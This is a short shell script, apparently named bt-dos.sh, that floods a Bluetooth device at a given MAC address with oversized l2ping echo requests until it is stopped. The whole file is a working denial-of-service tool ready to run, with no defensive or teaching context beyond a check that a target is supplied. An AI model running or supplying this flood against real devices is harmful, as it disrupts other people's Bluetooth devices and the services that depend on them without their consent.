#!/bin/sh
# BT DoS flood - requires explicit target MAC (no hardcoded target)
if [ -z "$1" ]; then
  echo "usage: bt-dos.sh <TARGET_MAC>"
  echo "Refusing to run without explicit target."
  exit 1
fi
TARGET="$1"
export PATH=/usr/sbin:/usr/bin:/bin:/sbin
echo "l2ping flood -> $TARGET (Ctrl-C to stop)"
exec l2ping -f -s 600 "$TARGET"
